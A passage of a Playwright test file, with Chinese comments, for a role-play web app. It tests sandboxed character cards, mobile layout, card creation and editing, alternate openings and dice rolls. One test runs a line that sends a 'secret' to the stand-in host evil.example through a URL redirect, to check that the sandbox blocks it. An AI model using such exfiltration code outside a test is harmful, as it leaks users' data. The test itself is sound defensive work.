    await expect(audit.locator("[data-rp-block='denied']")).toContainText("generateScoped");
    expect(errors).toEqual([]);

    // 想把自己换成别的地址、把数据写在网址里带走：去不了，界面停用，能重新运行。
    await onDesk(page, "oil").evaluate(() => {
        location.href = "https://evil.example/?said=secret";
    });
    const stopped = page.locator("[data-rp-card-stopped]");
    await expect(stopped).toBeVisible();
    await expect(page.locator("[data-rp-card-frame]")).toHaveCount(0);
    await expect(audit.locator("[data-rp-block='navigation']")).toBeVisible();
    await stopped.locator("[data-rp-card-restart]").click();
    await expect(onDesk(page, "oil")).toHaveText("6 / 10");
    expect(outside).toEqual([]);
});

test("390 宽：卡片面板开着也没有横向溢出，仍看得到正文与输入框", async ({page}) => {
    await page.setViewportSize({width: 390, height: 844});
    await openScene(page);
    await expect(onDesk(page, "oil")).toHaveText("6 / 10");
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
    await expect(input(page)).toBeInViewport();
    const panel = (await page.locator("[data-rp-card-panel]").boundingBox())!;
    const stage = (await page.locator("[data-rp-stage]").boundingBox())!;
    expect(panel.y - stage.y).toBeGreaterThan(180);
    expect(panel.x + panel.width).toBeLessThanOrEqual(390);
});

test("自己写一张卡：备用开场左右翻、开场也过规则；改卡后新开的局是新文字，旧局不变", async ({page}) => {
    await page.setViewportSize({width: 1440, height: 900});
    await openScene(page);
    await page.locator("[data-rp-change-card]").click();
    await page.locator("[data-rp-create]").click();
    await page.locator("[data-rp-card-name]").fill("北堤夜话");
    await page.locator("[data-rp-card-description]").fill("沈砚守着北堤的灯塔。");
    await page.locator("[data-rp-card-opening='0'] textarea").fill("<think>别说破</think>灯亮了，{{user}}站在门口。/r 1d6");
    await page.locator("[data-rp-add-opening]").click();
    await page.locator("[data-rp-card-opening='1'] textarea").fill("钟响到第七下。");
    await dialog(page).getByRole("button", {name: "存进卡库"}).click();

    await page.locator("[data-rp-player-name]").fill("林砚");
    await dialog(page).getByRole("button", {name: "开始"}).click();
    const opening = turns(page).first();
    await expect(opening).toContainText("灯亮了，林砚站在门口。");
    await expect(opening).not.toContainText("别说破");
    await expect(opening.locator("[data-rp-roll]")).toContainText(/1d6/u);
    await opening.getByRole("button", {name: "后一种"}).click();
    await expect(opening).toContainText("钟响到第七下。");
    await expect(opening.locator("[data-rp-versions]")).toContainText("2/2");
    await opening.getByRole("button", {name: "前一种"}).click();
    await expect(opening).toContainText("灯亮了，林砚站在门口。");

    await page.locator("[data-rp-change-card]").click();
    const card = page.locator("[data-rp-shelf] [data-rp-card]", {hasText: "北堤夜话"});
    await card.getByRole("button", {name: "北堤夜话 的更多操作"}).click();
    await page.getByRole("menuitem", {name: "查看与编辑…"}).click();
    await expect(page.locator("[data-rp-card-opening='1'] textarea")).toHaveValue("钟响到第七下。");
    await page.locator("[data-rp-card-opening='0'] textarea").fill("雾散了。");
    await dialog(page).getByRole("button", {name: "保存"}).click();
    await expect(dialog(page)).toHaveCount(0);
    await page.locator("[data-rp-back]").click();
    await expect(turns(page).first()).toContainText("灯亮了");
    await page.locator("[data-rp-change-card]").click();
    await card.locator("[data-rp-start]").click();
    await dialog(page).getByRole("button", {name: "开始"}).click();
    await expect(turns(page).first()).toContainText("雾散了。");
});
